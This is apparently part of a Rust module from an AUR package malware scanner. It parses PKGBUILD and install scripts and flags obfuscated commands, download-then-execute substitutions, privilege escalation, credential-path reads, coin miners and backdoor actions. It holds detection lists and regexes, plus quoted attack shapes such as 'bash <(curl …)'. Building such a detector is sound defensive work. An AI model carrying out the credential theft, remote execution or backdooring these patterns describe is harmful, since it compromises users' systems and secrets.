//! Command-level analysis: judge what runs, not what the text contains.
//!
//! Built on [`crate::shared::shell_commands`]. Every check here exists because
//! a 2026 AUR incident passed the text rules (see
//! `docs/research/aur-incidents-2026.md`):
//!
//! | Signal | Incident |
//! |---|---|
//! | `SA-OBFUSCATED-COMMAND` | Atomic Arch wave 3: `b''u''n${IFS}add`, `$'\x62\x75\x6e'` |
//! | `SA-SUBST-DOWNLOAD-EXEC` | `yyay` typosquats: `bash <(curl …)`; fake Chrome `python -c "$(curl …)"` |
//! | `SA-PRIV-ESC-IN-BUILD` | July 2026 ELF wave and `gentor`: `sudo ./validator` during the build |
//! | `P-PKG-MANAGER-AT-INSTALL` | Atomic Arch, plex-media-player: `npm install` / `bun add` in `.install` |
//! | `P-INSTALL-TOPLEVEL-CODE` | `yyay`: payload outside every `pre_`/`post_` function |
//! | `P-INSTALL-BACKDOOR` | hyprland-fixes, x11-qemu-validation, DirtyBlanket, rc-file defacement |
//! | `P-INSTALL-UNLISTED-COMMAND` | any of the above, and whatever comes next |
//!
//! Two surfaces are analysed differently. A *build* surface (PKGBUILD, a
//! committed helper script) legitimately runs compilers, package managers and
//! downloads. An *install* surface (`.install`, a shipped ALPM `.hook`) runs as
//! root after installation and in practice only updates caches, prints
//! messages and manages users and services; anything else is unusual there.
//! The install vocabulary below was measured on 110 real install scripts
//! (`cargo run --example corpus_survey`).

use crate::features::Feature;
use crate::shared::models::PackageContext;
use crate::shared::scoring::{Signal, SignalCategory, SignalRole};
use crate::shared::shell_commands::{self, NameForm, ShellCommand};
use regex::Regex;
use std::sync::LazyLock;

pub struct CommandAnalysis;

impl Feature for CommandAnalysis {
    fn analyze(&self, ctx: &PackageContext) -> Vec<Signal> {
        let mut signals = Vec::new();
        if let Some(ref content) = ctx.pkgbuild_content {
            signals.extend(analyze_build_text(content, ""));
        }
        if let Some(ref content) = ctx.install_script_content {
            signals.extend(analyze_install_text(content, "IS-", &ctx.name));
        }
        signals
    }
}

/// Programs that fetch remote content.
const DOWNLOADERS: &[&str] = crate::features::pipe_chain_analysis::DOWNLOADERS;

/// Programs that execute code given to them.
const EXECUTORS: &[&str] = &[
    "sh", "bash", "dash", "zsh", "ksh", "fish", "python", "python2", "python3", "perl", "ruby",
    "php", "node", "nodejs", "deno", "bun", "lua", "source", ".", "eval",
];

/// Commands that are harmless at the top level of an install script: colour
/// setup (`tput`, the Chrome/VSCodium template), heredoc-to-variable `read`.
const TOPLEVEL_HARMLESS: &[&str] = &[
    "tput", "read", "printf", "echo", "true", "false", ":", "set", "export", "declare", "local",
    "typeset", "readonly", "shopt", "unset", "return", "[", "[[", "test",
    // `op=$1; shift; $op "$@"`: the dispatcher pacman's old proto.install
    // ended with. libalpm sources the script without arguments, so it runs
    // nothing.
    "shift",
    // Text transforms used in top-level assignments
    // (`name=`echo $model | tr a-z A-Z``).
    "tr", "basename", "dirname", "uname",
];

/// What install scripts normally run. Measured on real `.install` files plus
/// the standard Arch housekeeping tools.
const INSTALL_VOCABULARY: &[&str] = &[
    // messages and control flow
    "echo", "printf", "tput", "true", "false", ":", "return", "exit", "shift", "continue",
    "break", "local", "read", "set", "export", "declare", "unset", "test", "[", "[[", "hash",
    "sleep", "msg", "msg2", "note", "warning", "error",
    // file handling inside the package's own paths
    "cat", "rm", "rmdir", "mkdir", "ln", "cp", "mv", "chmod", "chown", "chgrp", "install",
    "touch", "grep", "sed", "awk", "head", "tail", "cut", "tr", "sort", "uniq", "wc",
    "basename", "dirname", "readlink", "realpath", "stat", "find", "ls", "date", "id", "uname",
    "lspci", "lsmod", "vercmp", "command", "type", "which", "getent", "tee", "diff", "cmp",
    "setfacl", "setcap", "getcap", "unshare",
    // users, groups, services
    "groupadd", "groupdel", "groupmod", "useradd", "userdel", "usermod", "gpasswd",
    "systemd-sysusers", "systemd-tmpfiles", "systemctl", "loginctl", "udevadm", "kill",
    "pkill", "killall",
    // caches and registries
    "ldconfig", "depmod", "modprobe", "rmmod", "mkinitcpio", "dracut", "grub-mkconfig",
    "update-desktop-database", "update-mime-database", "gtk-update-icon-cache",
    "gtk4-update-icon-cache", "glib-compile-schemas", "gio-querymodules", "fc-cache", "mandb",
    "install-info", "xdg-icon-resource", "xdg-desktop-menu", "xdg-mime", "update-ca-trust",
    "trust", "gdk-pixbuf-query-loaders", "apparmor_parser", "dkms", "bootctl", "mkfontdir",
    "mkfontscale", "texhash", "mktexlsr", "fmtutil-sys", "updmap-sys", "sysctl", "env",
];

/// Package managers: invoking one fetches unpinned third-party code.
fn package_manager_install(name: &str, args: &[String]) -> bool {
    let first = args.first().map(String::as_str).unwrap_or("");
    match name {
        "npm" | "pnpm" | "yarn" | "bun" | "cnpm" => {
            matches!(first, "install" | "i" | "add" | "ci" | "x" | "exec" | "dlx" | "global")
        }
        "npx" | "bunx" | "pnpx" | "yarnpkg" => true,
        "pip" | "pip3" | "pipx" | "uv" | "poetry" => matches!(first, "install" | "add" | "run" | "pip"),
        "gem" | "cargo" | "go" | "composer" | "cpanm" | "cpan" | "luarocks" => {
            matches!(first, "install" | "get" | "require") || name == "cpanm"
        }
        n if n.starts_with("python") => {
            // python -m pip install
            args.windows(3).any(|w| w[0] == "-m" && w[1] == "pip" && w[2] == "install")
                || args.windows(2).any(|w| w[0] == "-mpip" && w[1] == "install")
        }
        _ => false,
    }
}

/// Whether `name` belongs to the ordinary install-script vocabulary
/// (`systemctl`, `getent`, `echo`, …).
pub fn is_usual_install_command(name: &str) -> bool {
    INSTALL_VOCABULARY.contains(&name) || TOPLEVEL_HARMLESS.contains(&name)
}

/// Interpreters that take an inline program.
const INLINE_INTERPRETERS: &[&str] = &[
    "python", "python2", "python3", "perl", "ruby", "node", "nodejs", "php", "lua", "deno", "bun",
];

/// Paths that hold secrets. Reading one during a build or install is theft:
/// nothing a package builds needs the user's keys or browser profile.
const CREDENTIAL_MARKERS: &[&str] = &[
    ".ssh/", ".ssh", ".gnupg", ".aws/", ".kube/", ".docker/config.json", ".git-credentials",
    ".netrc", ".npmrc", ".pypirc", ".config/gh/", ".password-store", ".local/share/keyrings",
    ".mozilla/firefox", ".config/google-chrome", ".config/chromium", ".config/BraveSoftware",
    ".config/discord", "Local Storage/leveldb", ".electrum", ".bitcoin/wallet", ".config/Exodus",
    ".ethereum/keystore", ".config/Signal", ".local/share/TelegramDesktop",
];

/// Coin miners.
const MINERS: &[&str] = &[
    "xmrig", "xmr-stak", "cpuminer", "minerd", "ethminer", "t-rex", "nbminer", "lolminer",
    "gminer", "teamredminer", "phoenixminer", "srbminer", "srbminer-multi", "bfgminer", "cgminer",
];

/// `-c`, `-e` (and perl's `-MModule`) program text of an interpreter call.
fn inline_program(args: &[String]) -> Option<String> {
    let mut modules = Vec::new();
    for (i, a) in args.iter().enumerate() {
        if a.starts_with("-M") || a.starts_with("-r") && a.len() > 2 {
            modules.push(a.clone());
        }
        if matches!(a.as_str(), "-c" | "-e" | "-E" | "-r" | "--eval" | "-p" | "-pe" | "-ne" | "-le") {
            let prog = args.get(i + 1).cloned().unwrap_or_default();
            return Some(format!("{} {}", modules.join(" "), prog));
        }
    }
    None
}

/// An inline program that both obtains code (network or decoding) and runs it.
fn inline_fetch_or_decode_exec(program: &str) -> Option<&'static str> {
    static FETCH: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"urlopen|urllib|requests\.(get|post)|http\.client|LWP|HTTP::Tiny|\bget\(|https?\.get|fetch\(|open-uri|URI\.open|Net::HTTP|socket\.|IO::Socket|file_get_contents\(\s*['\x22]https?:").unwrap()
    });
    static DECODE: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"b64decode|base64|decodebytes|unhexlify|fromhex|zlib\.decompress|marshal\.loads|Buffer\.from|unpack\(|pack\(|decode_base64|atob\(").unwrap()
    });
    static EXEC: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"\bexec\b|\beval\b|compile\(|system\(|Function\(|__import__|child_process|spawn|popen|instance_eval|\bload\(|`").unwrap()
    });
    if !EXEC.is_match(program) {
        return None;
    }
    if FETCH.is_match(program) {
        Some("downloads and executes code")
    } else if DECODE.is_match(program) {
        Some("decodes and executes code")
    } else {
        None
    }
}

/// Languages a committed helper script can be written in, by extension and
/// by shebang interpreter.
const SCRIPT_EXTENSIONS: &[&str] = &["py", "pl", "pm", "rb", "js", "mjs", "cjs", "php", "lua", "ts"];

fn script_language(name: &str, content: &str) -> bool {
    let base = shell_commands::basename(name);
    if base.rsplit_once('.').is_some_and(|(_, ext)| SCRIPT_EXTENSIONS.contains(&ext)) {
        return true;
    }
    content
        .lines()
        .next()
        .and_then(|l| l.strip_prefix("#!"))
        .is_some_and(|sb| {
            sb.split(['/', ' '])
                .any(|w| INLINE_INTERPRETERS.contains(&w) || w.starts_with("python3."))
        })
}

/// Executing code obtained at run time, in a whole file. Narrower than the
/// inline-program check: a build script that downloads and then runs `tar`
/// through `subprocess` is ordinary, so shelling out does not count; only
/// evaluating code does.
fn file_fetch_or_decode_exec(content: &str) -> Option<(&'static str, String)> {
    // Builtin evaluation only: `re.compile(`, `json.load(`, `def compile` and
    // `x.exec_module(` are method calls or definitions, not eval.
    static EXEC: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"(?:^|[^.\w])(?:exec|eval|compile|loadstring|Function|instance_eval)\s*\(|marshal\.loads|vm\.run|runInThisContext|(?:^|[^.\w])eval\s+\$").unwrap()
    });
    static FETCH: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"urlopen|requests\.(get|post)|http\.client|LWP|HTTP::Tiny|https?\.get|\bfetch\(|open-uri|URI\.open|Net::HTTP|IO::Socket|file_get_contents\(\s*['\x22]https?:").unwrap()
    });
    static DECODE: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"b64decode|decodebytes|unhexlify|fromhex|zlib\.decompress|marshal\.loads|decode_base64|atob\(|Buffer\.from\([^)]*base64").unwrap()
    });
    static ASSIGN: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"^\s*(?:(?:my|local|let|const|var)\s+)?\$?([A-Za-z_]\w*)\s*=[^=]").unwrap()
    });

    // Names that hold downloaded or decoded data, followed through plain
    // assignments (`r = urlopen(u)`, `body = r.read()`).
    let mut tainted: Vec<(String, &'static str)> = Vec::new();
    let origin = |l: &str, tainted: &[(String, &'static str)]| -> Option<&'static str> {
        if FETCH.is_match(l) {
            return Some("downloads and executes code");
        }
        if DECODE.is_match(l) {
            return Some("decodes and executes code");
        }
        tainted.iter().find(|(n, _)| mentions(l, n)).map(|(_, w)| *w)
    };
    for _ in 0..4 {
        let before = tainted.len();
        for l in content.lines() {
            if let Some(c) = ASSIGN.captures(l) {
                let name = c[1].to_string();
                if tainted.iter().any(|(n, _)| *n == name) {
                    continue;
                }
                let rhs = &l[c.get(0).unwrap().end() - 1..];
                if let Some(w) = origin(rhs, &tainted) {
                    tainted.push((name, w));
                }
            }
        }
        if tainted.len() == before {
            break;
        }
    }
    content.lines().find_map(|l| {
        EXEC.find(l)?;
        let what = origin(l, &tainted)?;
        Some((what, l.trim().to_string()))
    })
}

/// `name` used as an identifier in `line`.
fn mentions(line: &str, name: &str) -> bool {
    line.match_indices(name).any(|(i, _)| {
        let ok = |c: Option<char>| !c.is_some_and(|c| c.is_alphanumeric() || c == '_');
        ok(line[..i].chars().next_back()) && ok(line[i + name.len()..].chars().next())
    })
}

/// A committed non-shell script the build runs (`python3 helper.py`,
/// `node fix.js`, `./helper` with a python shebang) that downloads or decodes
/// code and evaluates it. Moving the payload out of shell would otherwise
/// skip every check.
/// The PKGBUILD command that runs or sources the committed file `name`:
/// through an interpreter (`python3 x.py`, `bash x`), directly (`./x`), or
/// `source`/`.`.
fn build_command_running(name: &str, pkgbuild: &str) -> Option<ShellCommand> {
    let base = shell_commands::basename(name);
    let resolved = shell_commands::resolve_constants(pkgbuild);
    let parsed = shell_commands::parse(&resolved);
    parsed.commands.into_iter().find(|c| {
        let (eff, args, _) = c.effective();
        let via_interpreter = (INLINE_INTERPRETERS.contains(&eff.as_str())
            || eff.starts_with("python3.")
            || matches!(eff.as_str(), "sh" | "bash" | "dash" | "zsh" | "source" | "."))
            && args.iter().any(|a| shell_commands::basename(a.trim_matches('"')) == base);
        let direct = shell_commands::basename(&c.effective_program_path()) == base;
        via_interpreter || direct
    })
}

/// Whether the PKGBUILD runs or sources the committed file `name`.
pub fn build_runs(name: &str, pkgbuild: &str) -> bool {
    build_command_running(name, pkgbuild).is_some()
}

pub fn analyze_run_script(name: &str, content: &str, pkgbuild: &str, prefix: &str) -> Vec<Signal> {
    if !script_language(name, content) {
        return Vec::new();
    }
    let Some(cmd) = build_command_running(name, pkgbuild) else {
        return Vec::new();
    };
    let Some((what, line)) = file_fetch_or_decode_exec(content) else {
        return Vec::new();
    };
    vec![
        Signal::new(&format!("{prefix}SA-INLINE-FETCH-EXEC"), SignalCategory::Pkgbuild, 95)
            .with_role(SignalRole::Composition)
            .with_description(format!(
                "committed script '{name}' {what}, and the build runs it ('{}')",
                cmd.text
            ))
            .with_line(line)
            .as_gate(),
    ]
}

/// Whether a substitution fetches remote content to stdout.
fn substitution_downloads(sub: &shell_commands::Substitution) -> Option<&str> {
    sub.inner.iter().zip(sub.inner_text.iter()).find_map(|(name, text)| {
        let name = name.as_str();
        DOWNLOADERS.contains(&name)
            .then_some(())
            .filter(|_| crate::features::pipe_chain_analysis::downloads_to_stdout(text, name))
            .map(|_| name)
    }).and_then(|n| DOWNLOADERS.iter().find(|d| **d == n).copied())
}

fn signal(prefix: &str, id: &str, points: u32, desc: String, cmd: &ShellCommand) -> Signal {
    Signal::new(&format!("{prefix}{id}"), SignalCategory::Pkgbuild, points)
        .with_description(desc)
        .with_line(cmd.text.clone())
}

/// Checks that apply wherever shell runs.
fn common_checks(cmds: &[ShellCommand], prefix: &str, where_: &str) -> Vec<Signal> {
    let mut out = Vec::new();
    for c in cmds {
        if let NameForm::Obfuscated(why) = c.name_form {
            out.push(
                signal(
                    prefix,
                    "SA-OBFUSCATED-COMMAND",
                    95,
                    format!(
                        "command name hidden with a shell trick ({why}); it runs '{}'{where_}",
                        c.name
                    ),
                    c,
                )
                .with_role(SignalRole::Composition)
                .as_gate(),
            );
        }
        let (eff, args, _) = c.effective();

        if INLINE_INTERPRETERS.iter().any(|i| eff == *i || eff.starts_with("python3."))
            && let Some(program) = inline_program(&args)
            && let Some(what) = inline_fetch_or_decode_exec(&program)
        {
            out.push(
                signal(prefix, "SA-INLINE-FETCH-EXEC", 95, format!("inline '{eff}' program {what}{where_}"), c)
                    .with_role(SignalRole::Composition)
                    .as_gate(),
            );
        }

        if let Some(marker) = c
            .args
            .iter()
            .chain(c.writes_to.iter())
            .chain(std::iter::once(&c.name))
            .filter(|a| !a.contains("pkgdir") && !a.contains("srcdir"))
            .filter(|a| a.starts_with('~') || a.contains("$HOME") || a.contains("${HOME}") || a.starts_with("/root/") || a.starts_with("/home/") || a.contains("/etc/shadow"))
            .find_map(|a| CREDENTIAL_MARKERS.iter().find(|m| a.contains(*m)).or(a.contains("/etc/shadow").then_some(&"/etc/shadow")))
        {
            out.push(
                signal(prefix, "SA-CREDENTIAL-READ", 92, format!("'{eff}' touches a secret store ({marker}) of the user running the build{where_}"), c)
                    .with_role(SignalRole::Composition)
                    .as_gate(),
            );
        }

        if MINERS.contains(&eff.as_str())
            && args.iter().any(|a| matches!(a.as_str(), "-o" | "--url" | "--pool" | "-u" | "--user") || a.contains("stratum") || a.contains("pool"))
        {
            out.push(
                signal(prefix, "SA-MINER-RUN", 95, format!("coin miner '{eff}' started with pool arguments{where_}"), c)
                    .with_role(SignalRole::Composition)
                    .as_gate(),
            );
        }

        if EXECUTORS.contains(&eff.as_str()) {
            for sub in &c.substitutions {
                if let Some((dec, _)) = sub
                    .inner
                    .iter()
                    .zip(sub.inner_text.iter())
                    .find(|(n, txt)| {
                        crate::features::pipe_chain_analysis::DECODERS.contains(&n.as_str())
                            && crate::features::pipe_chain_analysis::decoder_is_decoding(txt, n)
                    })
                {
                    out.push(
                        signal(prefix, "SA-SUBST-DECODE-EXEC", 90, format!("'{dec}' output executed by '{eff}' through $(...){where_}"), c)
                            .with_role(SignalRole::Composition)
                            .as_gate(),
                    );
                }
            }
            for sub in &c.substitutions {
                if let Some(dl) = substitution_downloads(sub) {
                    let form = if sub.process { "<(...)" } else { "$(...)" };
                    out.push(
                        signal(
                            prefix,
                            "SA-SUBST-DOWNLOAD-EXEC",
                            95,
                            format!("'{dl}' output executed by '{eff}' through {form}{where_}"),
                            c,
                        )
                        .with_role(SignalRole::Composition)
                        .as_gate(),
                    );
                }
            }
        }
    }
    out
}

/// Where a downloader writes its output file, if it writes one.
fn download_output(eff: &str, args: &[String]) -> Option<String> {
    let mut i = 0;
    while i < args.len() {
        let a = args[i].as_str();
        let next = || args.get(i + 1).cloned();
        let value = match eff {
            "curl" => match a {
                "-o" | "--output" => next(),
                _ if a.starts_with("--output=") => Some(a["--output=".len()..].to_string()),
                _ if a.starts_with('-') && !a.starts_with("--") && a.ends_with('o') => next(),
                _ => None,
            },
            "wget" => match a {
                "-O" | "--output-document" => next(),
                _ if a.starts_with("--output-document=") => Some(a["--output-document=".len()..].to_string()),
                _ if a.starts_with('-') && !a.starts_with("--") && a.ends_with('O') => next(),
                _ => None,
            },
            _ => None,
        };
        if let Some(v) = value {
            return (v != "-").then_some(v);
        }
        i += 1;
    }
    None
}

/// `downloaded` ending in `/` is a cloned directory: anything under it counts.
fn same_path(a: &str, downloaded: &str) -> bool {
    let norm = |p: &str| p.trim_start_matches("./").to_string();
    if a.is_empty() {
        return false;
    }
    if downloaded.ends_with('/') {
        return norm(a).starts_with(&norm(downloaded));
    }
    norm(a) == norm(downloaded)
}

/// Directory a `git clone` writes to.
fn clone_target(args: &[String]) -> Option<String> {
    let mut operands = Vec::new();
    let mut i = 0;
    while i < args.len() {
        let a = args[i].as_str();
        if matches!(a, "--depth" | "-b" | "--branch" | "-o" | "--origin" | "-c" | "--config" | "--reference" | "-j" | "--jobs" | "--filter" | "--separate-git-dir") {
            i += 2;
            continue;
        }
        if !a.starts_with('-') {
            operands.push(a.to_string());
        }
        i += 1;
    }
    match operands.as_slice() {
        [_, dir, ..] => Some(dir.trim_end_matches('/').to_string()),
        [url] => Some(url.trim_end_matches('/').rsplit('/').next()?.trim_end_matches(".git").to_string()),
        _ => None,
    }
}

/// A file is downloaded and later executed: as the program, by an
/// interpreter, or by `source`. Extracting or installing it is not execution.
fn download_then_run(cmds: &[ShellCommand], prefix: &str, where_: &str) -> Vec<Signal> {
    let mut downloaded: Vec<(String, &str, usize)> = Vec::new();
    let mut out = Vec::new();
    for c in cmds {
        let (eff, args, _) = c.effective();
        if let Some(dl) = DOWNLOADERS.iter().find(|d| **d == eff)
            && let Some(path) = download_output(&eff, &args)
        {
            downloaded.push((path, dl, c.line));
            continue;
        }
        if eff == "git" && args.first().map(String::as_str) == Some("clone") {
            if let Some(dir) = clone_target(&args[1..]) {
                downloaded.push((format!("{dir}/"), "git clone", c.line));
            }
            continue;
        }
        let program = c.effective_program_path();
        let first_operand = args.iter().find(|a| !a.starts_with('-'));
        for (path, dl, line) in &downloaded {
            let runs_it = same_path(&program, path)
                || EXECUTORS.contains(&eff.as_str()) && first_operand.is_some_and(|a| same_path(a, path));
            if runs_it && c.line >= *line {
                out.push(
                    signal(
                        prefix,
                        "SA-DOWNLOAD-THEN-EXEC",
                        95,
                        format!("'{path}' is fetched with '{dl}' (line {line}) and then executed{where_}"),
                        c,
                    )
                    .with_role(SignalRole::Composition)
                    .as_gate(),
                );
            }
        }
    }
    out
}

/// Whether a privileged command runs code that came with the package: a
/// relative or `$srcdir` program, or an interpreter, shell or build tool
/// given a relative script (`sudo python setup.py install`, `sudo make install`).
fn runs_package_code(c: &ShellCommand) -> bool {
    let local = |p: &str| {
        let p = p.trim_matches('"');
        p.starts_with("./")
            || p.starts_with("../")
            || p.contains("srcdir")
            || (!p.starts_with('/') && !p.starts_with('$') && p.contains('/'))
    };
    let (eff, args, _) = c.effective();
    if local(&c.effective_program_path()) {
        return true;
    }
    let runner = INLINE_INTERPRETERS.contains(&eff.as_str())
        || eff.starts_with("python")
        || matches!(eff.as_str(), "sh" | "bash" | "dash" | "zsh" | "make" | "ninja" | "cmake" | "meson");
    runner
        && match args.iter().find(|a| !a.starts_with('-')) {
            Some(a) => !a.starts_with('/') || local(a),
            None => matches!(eff.as_str(), "make" | "ninja"),
        }
}

/// PKGBUILD and committed helper scripts.
pub fn analyze_build_text(content: &str, prefix: &str) -> Vec<Signal> {
    let resolved = shell_commands::resolve_constants(content);
    let parsed = shell_commands::parse(&resolved);
    let mut out = common_checks(&parsed.commands, prefix, "");
    out.extend(download_then_run(&parsed.commands, prefix, ""));
    for c in &parsed.commands {
        let (eff, _, wrappers) = c.effective();
        if let Some(w) = wrappers
            .iter()
            .find(|w| matches!(w.as_str(), "sudo" | "doas" | "pkexec" | "run0"))
            && c.from_heredoc.is_none()
        {
            // Root for the package's own code (`sudo ./setup`, gentor and the
            // committed-ELF campaigns) is an attack shape; root for a system
            // tool (`sudo rm -rf /opt/x`) is careless packaging.
            let (id, why) = if runs_package_code(c) {
                ("SA-PRIV-ESC-IN-BUILD", "runs the package's own code as root")
            } else {
                ("SA-SUDO-IN-BUILD", "a system command as root")
            };
            out.push(
                signal(
                    prefix,
                    id,
                    90,
                    format!(
                        "'{w} {eff}' during makepkg, {why}: building never needs root, and an AUR helper's cached sudo credentials make this run silently"
                    ),
                    c,
                )
                .with_role(SignalRole::Composition)
                .as_gate(),
            );
        }
        let (eff_name, eff_args, _) = c.effective();
        let global = match eff_name.as_str() {
            "npm" | "pnpm" | "yarn" | "bun" => eff_args.iter().any(|a| matches!(a.as_str(), "-g" | "--global" | "--location=global" | "global")),
            n if n.starts_with("pip") || n.starts_with("python") => eff_args.iter().any(|a| matches!(a.as_str(), "--user" | "--break-system-packages")),
            "gem" => eff_args.iter().any(|a| a == "--user-install") || !eff_args.iter().any(|a| a.starts_with("--install-dir") || a.starts_with("-i")),
            _ => false,
        };
        // `npm install -g --prefix "$pkgdir/usr"` is the Arch nodejs packaging
        // guideline: global flags into $pkgdir install into the package.
        // So does any explicit destination (`--prefix "$srcdir/root"`,
        // `gem install --build-root tmp`): only an install with none lands in
        // the system or the user's home.
        let into_package = eff_args.iter().any(|a| {
            a.contains("pkgdir")
                || a.contains("srcdir")
                || ["--prefix", "--root", "--build-root", "--install-dir", "--target", "--home", "-i", "-t"]
                    .iter()
                    .any(|f| a == f || a.starts_with(&format!("{f}=")))
        });
        // `HOME=$srcdir gem install`, `export GEM_HOME=...`: the install
        // goes where the build points it, not into the system or the home.
        let redirected = {
            let before_name = c.text.split_once(&format!(" {}", c.name_raw)).map_or("", |(b, _)| b);
            let env_prefix = |s: &str| {
                ["HOME=", "GEM_HOME=", "PYTHONUSERBASE=", "NPM_CONFIG_PREFIX=", "npm_config_prefix="]
                    .iter()
                    .any(|v| s.split_whitespace().any(|w| w.starts_with(v)))
            };
            env_prefix(before_name)
                || resolved.lines().any(|l| {
                    let l = l.trim_start();
                    l.starts_with("export ") && env_prefix(&l[7..])
                })
        };
        if global && !into_package && !redirected && package_manager_install(&eff_name, &eff_args) {
            out.push(
                signal(prefix, "SA-GLOBAL-PKG-INSTALL", 90, format!("'{eff_name}' installs packages into the system or the user's home during the build, outside pacman's control"), c)
                    .with_role(SignalRole::Composition)
                    .as_gate(),
            );
        }
        if eff == "su" && c.args.iter().any(|a| a == "-c") {
            out.push(
                signal(prefix, "SA-PRIV-ESC-IN-BUILD", 90, "'su -c' during makepkg".into(), c)
                    .with_role(SignalRole::Composition)
                    .as_gate(),
            );
        }
    }
    dedupe(out)
}

/// `.install` scriptlets and the `Exec` lines of shipped ALPM hooks.
pub fn analyze_install_text(content: &str, prefix: &str, pkg_name: &str) -> Vec<Signal> {
    let resolved = shell_commands::resolve_constants(content);
    let parsed = shell_commands::parse(&resolved);
    let cmds = &parsed.commands;
    let mut out = common_checks(cmds, prefix, " (runs as root at install time)");
    out.extend(download_then_run(cmds, prefix, " (runs as root at install time)"));

    let own_tokens: Vec<&str> = pkg_name
        .split(['-', '_', '.'])
        .filter(|t| t.len() >= 3 && !matches!(*t, "bin" | "git" | "cli"))
        .collect();
    let mut unlisted: Vec<String> = Vec::new();

    for c in cmds {
        let (eff, args, _) = c.effective();

        if package_manager_install(&eff, &args) {
            out.push(
                signal(
                    prefix,
                    "P-PKG-MANAGER-AT-INSTALL",
                    95,
                    format!(
                        "'{eff} {}' at install time: fetches unpinned third-party code as root (Atomic Arch shape)",
                        args.first().map(String::as_str).unwrap_or("")
                    ),
                    c,
                )
                .with_role(SignalRole::Composition)
                .as_gate(),
            );
        }

        // Calling the script's own function at the top level runs code that
        // is analysed as install code anyway.
        let own_function = parsed.functions.contains(&eff) || {
            // `$op "$@"` after `op=$1`, or `$1 "$@"`: the argument dispatcher.
            let var = c.name_raw.trim_matches('"').trim_start_matches('$').trim_matches(['{', '}']);
            var == "1" || (!var.is_empty() && resolved.lines().any(|l| l.trim() == format!("{var}=$1") || l.trim() == format!("{var}=\"$1\"")))
        };
        if c.function.is_none() && c.from_heredoc.is_none() && !TOPLEVEL_HARMLESS.contains(&eff.as_str()) && !own_function {
            out.push(
                signal(
                    prefix,
                    "P-INSTALL-TOPLEVEL-CODE",
                    90,
                    format!(
                        "'{eff}' runs at the top level of the install script, outside every pre_/post_ function: it executes whenever pacman loads the scriptlet"
                    ),
                    c,
                )
                .with_role(SignalRole::Composition)
                .as_gate(),
            );
        }

        let known = INSTALL_VOCABULARY.contains(&eff.as_str())
            || parsed.functions.iter().any(|f| *f == eff)
            || matches!(c.name_form, NameForm::Variable | NameForm::Path)
            || c.name.contains('/') && (c.name.starts_with("/usr/") || c.name.starts_with("usr/") || c.name.starts_with("/opt/") || c.name.starts_with("opt/"))
            || own_tokens.iter().any(|t| eff.contains(t))
            || eff.is_empty()
            || eff == "{"
            || eff == "}";
        if !known && !unlisted.contains(&eff) {
            unlisted.push(eff.clone());
        }
    }

    if !unlisted.is_empty() {
        out.push(
            Signal::new(&format!("{prefix}P-INSTALL-UNLISTED-COMMAND"), SignalCategory::Pkgbuild, 40)
                .with_description(format!(
                    "install script runs commands outside the usual install-script vocabulary: {}",
                    unlisted.join(", ")
                )),
        );
    }

    out.extend(backdoor_checks(cmds, prefix));
    dedupe(out)
}

/// Access-granting and anti-forensic actions from an install script.
///
/// Strong indicators never occur in the 110 benign install scripts surveyed
/// and gate alone. Weak ones have legitimate uses (chrome-sandbox is SUID,
/// some services need linger) and gate only in combination.
fn backdoor_checks(cmds: &[ShellCommand], prefix: &str) -> Vec<Signal> {
    let mut strong: Vec<(&'static str, &ShellCommand)> = Vec::new();
    let mut weak: Vec<(&'static str, &ShellCommand)> = Vec::new();

    for c in cmds {
        let (eff, args, _) = c.effective();
        let joined = args.join(" ");
        let payload = format!("{} {}", c.text, c.heredoc_text.as_deref().unwrap_or(""));
        let mut targets: Vec<String> = c.writes_to.clone();
        if matches!(eff.as_str(), "tee" | "sed") {
            targets.extend(args.iter().filter(|a| !a.starts_with('-')).cloned());
        } else if matches!(eff.as_str(), "cp" | "install" | "ln" | "mv") {
            // Only the destination is written: `-t DIR`, else the last operand.
            // `mv /root/.config/x /etc/x` moves data out of a home.
            let dest = args
                .iter()
                .position(|a| a == "-t" || a == "--target-directory")
                .and_then(|i| args.get(i + 1))
                .or_else(|| args.iter().find_map(|a| a.strip_prefix("--target-directory=").map(|_| a)))
                .or_else(|| args.iter().rfind(|a| !a.starts_with('-')));
            targets.extend(dest.cloned());
        }
        let writes = |needle: &str| targets.iter().any(|t| t.contains(needle));

        if writes("sudoers") && payload.contains("NOPASSWD") {
            strong.push(("passwordless sudo granted", c));
        }
        if writes("ld.so.preload") {
            strong.push(("/etc/ld.so.preload written (library injection into every process)", c));
        }
        if writes("authorized_keys") {
            strong.push(("SSH authorized_keys written", c));
        }
        if writes("sshd_config") && (payload.contains("PermitRootLogin") || payload.contains("PasswordAuthentication")) {
            strong.push(("sshd login policy changed", c));
        }
        if targets.iter().any(|t| {
            t.starts_with("/home/") || t.starts_with('~') || t.contains("$HOME") || t.starts_with("/root/")
        }) {
            strong.push(("writes into user home directories", c));
        }
        match eff.as_str() {
            "tailscale" if joined.contains("up") || joined.contains("login") => {
                strong.push(("enrols the machine in a remote network (tailscale)", c))
            }
            "zerotier-cli" if joined.contains("join") => strong.push(("joins a ZeroTier network", c)),
            "ngrok" | "cloudflared" | "frpc" | "chisel" => strong.push(("opens a tunnel to the internet", c)),
            "journalctl" if joined.contains("--vacuum") => strong.push(("wipes the journal", c)),
            "history" if joined.contains("-c") => strong.push(("clears shell history", c)),
            "shred" | "truncate" if joined.contains("/var/log") => strong.push(("wipes system logs", c)),
            "chpasswd" => strong.push(("sets a password non-interactively", c)),
            "bpftool" if joined.contains("prog load") || joined.contains("prog loadall") => {
                strong.push(("loads an eBPF program", c))
            }
            "passwd" if joined.contains("--stdin") => strong.push(("sets a password non-interactively", c)),
            "useradd" | "usermod"
                if args.iter().any(|a| a == "-p" || a.starts_with("--password")) =>
            {
                strong.push(("creates a user with a preset password", c))
            }
            _ => {}
        }

        // weak
        if eff == "chmod" && args.iter().any(|a| a.contains("+s") || (a.len() == 4 && a.starts_with(['4', '2', '6']) && a.chars().all(|ch| ch.is_ascii_digit()))) {
            weak.push(("sets a SUID/SGID bit", c));
        }
        if eff == "chattr" && joined.contains("+i") {
            weak.push(("makes a file immutable", c));
        }
        if eff == "loginctl" && joined.contains("enable-linger") {
            weak.push(("keeps user services running without a login (linger)", c));
        }
